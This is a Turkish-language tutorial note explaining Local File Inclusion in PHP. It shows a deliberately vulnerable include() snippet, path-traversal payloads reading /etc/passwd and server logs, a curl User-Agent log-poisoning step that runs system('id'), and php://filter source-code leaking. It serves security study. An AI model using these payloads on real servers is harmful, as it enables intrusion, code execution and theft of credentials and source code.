# Local File Inclusion (LFI)

## Nedir?
Saldırganın, web uygulamasına **yerel dosyaları dahil ettirerek** sunucudaki hassas bilgilere erişmesini sağlayan zafiyet. Kullanıcıdan alınan dosya adı/yol girdisinin doğrulanmaması veya yetersiz kontrolü sonucu oluşur.

## Temel Mekanizma

```php
<?php
    $file = $_GET['page'];
    include($file);
?>
```

- `page` parametresi doğrudan `include`'a gidiyor.
- `page=../../../../etc/passwd` → sunucu `/etc/passwd` dosyasını dahil eder.
- `../`: Linux'ta bir üst dizine çıkma ifadesi.

**Neden çok sayıda `../` kullanılır?** Uygulama verilen yolu kendi çalışma dizinine (ör. `/var/www/html/project`) göre arar. Hedefe (`/etc/passwd`) ulaşmak için önce kök dizine (`/`) çıkmak gerekir; bu yüzden payload'a yeterli sayıda `../` eklenir.

## Saldırı Senaryoları

### 1. Hassas Dosya Okuma
| Linux | Windows |
|---|---|
| `/etc/passwd`, `/etc/hosts` | `C:\Windows\win.ini` |
| `/var/log/apache2/access.log` | `C:\Windows\System32\drivers\etc\hosts` |

### 2. Log Dosyalarına Erişim
```
http://example.com/index.php?page=../../../../var/log/apache2/access.log
```

### 3. PHP Kod Enjeksiyonu (Log Poisoning)
Fikir: Zararlı PHP kodunu önce bir yolla log dosyasına yazdırıp, sonra LFI ile o log dosyasını dahil ederek çalıştırmak.

**Adım 1 — Kodu loga yazdırma:** `User-Agent` başlığına PHP kodu enjekte edilir (adres çubuğu yetmez; Burp Suite veya curl gerekir):
```
curl -A "<?php system('id'); ?>" http://example.com/
```

**Adım 2 — Logu dahil ettirerek çalıştırma:**
```
http://example.com/index.php?page=../../../../var/log/apache2/access.log
```

**Koşullar:**
- Log dosyası web sunucusu kullanıcısı (`www-data` vb.) tarafından okunabilir olmalı.
- Hatalı yazılmış kod loga kalıcı olarak işler; sonraki her dahil etme denemesinde ayrıştırma hatası oluşur ve teknik bir daha çalışmaz.

### 4. `php://filter` ile Kaynak Kod Okuma
- Normalde `.php` dosyası `include` edilince **çalıştırılır** → kaynak kod (ör. veritabanı bilgileri) görünmez, yalnızca çıktı görünür.
- `php://filter/convert.base64-encode/` kullanılırsa dosya **çalıştırılmaz**, içeriği Base64'e çevrilip metin olarak basılır → kaynak kod okunabilir hale gelir.

**Akış:**
```
1. İstek:  php://filter/convert.base64-encode/resource=home.php
2. Çıktı:  PD9waHAKCmVjaG8gImhlbGxvIHdvcmxkIjsKCj8+
3. Çözme:  echo '...' | base64 --decode
4. Sonuç:
<?php
echo "hello world";
?>
```

## Ek notlar (kaynak metinde yok)
- Log poisoning için log dosyasının yolunun bilinmesi gerekir; yaygın yollar (`/var/log/apache2/access.log`, `/var/log/nginx/access.log`) denenebilir, ama sunucu yapılandırmasına göre değişir.
- `php://filter` zinciri, farklı filtrelerle (ör. `rot13`, çoklu encode) zorlaştırılabilir; amaç her zaman kodu **çalıştırmadan** içeriği sızdırmaktır.
- Log poisoning çalışmazsa (log okunamıyorsa), `php://input` veya `data://` gibi diğer PHP wrapper'ları LFI'yı RCE'ye çevirmek için denenebilir — ileride ayrı bir başlık olabilir.
